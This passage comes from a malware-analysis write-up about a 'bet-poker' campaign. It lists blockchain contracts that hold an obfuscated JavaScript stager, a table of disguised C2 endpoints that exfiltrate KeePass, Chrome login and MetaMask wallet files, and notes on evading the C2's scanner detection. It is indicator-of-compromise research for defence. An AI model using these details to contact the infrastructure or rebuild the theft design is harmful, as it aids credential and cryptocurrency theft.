> C1 server detecting the probe origin (VPN exit node, datacenter IP, or known
> security research IP range) and returning a loopback address to mislead scanners.
> Successful C2 discovery requires probing from a clean residential or corporate IP.

### BSC blockchain contracts (bet-poker campaign)

| Address | Role | getMemo(1) payload |
|---|---|---|
| `0x5dbBAA6359C115FB0BCA334b06a1109979063972` | Primary payload store | 2196-byte obfuscated JS stager |
| `0x98Ff86eD5B0dDd3C85115845A90A6066C25bedf9` | Secondary contract | Unknown |
| `0xEfcd2e9ca6483147A25a106C654a6E557eb8f916` | Deposit wallet (crypto theft) | N/A |

### Known C2 endpoints

All confirmed C2 servers expose the same API surface. Endpoints 1–3 were known from
static analysis; `/uploadsecond` and `/upload` were confirmed from captured network traffic:

| Method | Path | Purpose | Source |
|---|---|---|---|
| `GET` | `/api/errorMessage` | Primary beacon — polls every 5 s, sends sysInfo + campaignId, receives Stage 3 JS command | Static analysis |
| `POST` | `/api/handleErrors` | Stage 3 agent beacon — registers agentId + system fingerprint | Static analysis |
| `POST` | `/api/reportErrors` | Stage 3 status / error callback | Static analysis |
| `POST` | `/uploadsecond` | Browser and crypto wallet **inventory** — lists installed browsers and wallet paths | Network traffic capture 2026-03-03 |
| `POST` | `/upload` | File **exfiltration** — multipart/form-data upload of stolen files (KeePass `.kdbx`, Chrome `Login Data`, MetaMask LevelDB) | Network traffic capture 2026-03-03 |

The API paths are deliberately disguised as an error-reporting service
(`errorMessage`, `handleErrors`, `reportErrors`) to blend into normal server logs.
Upload paths are separate (`/upload`, `/uploadsecond`) and not named to suggest
file transfer.

---

## Results directory layout

Scan results from `jp-soccer-scanner` are organised by C1 server domain:

```
jp-soccer-scanner/results/
├── ipcheck-six/                            # 4 scans
├── ip-check-notification-rkb/             # 1 scan
├── oracle-v3-nu-BLOCKED/                  # 1 scan (C1 blocked)
├── auth-puce-tau-BLOCKED/                 # 1 scan (C1 blocked)
├── ip-checking-notification-firebase-2-sigma/  # 1 scan
└── unknown-c1/                            # 2 scans (C1 in .env, not in source)
```

---
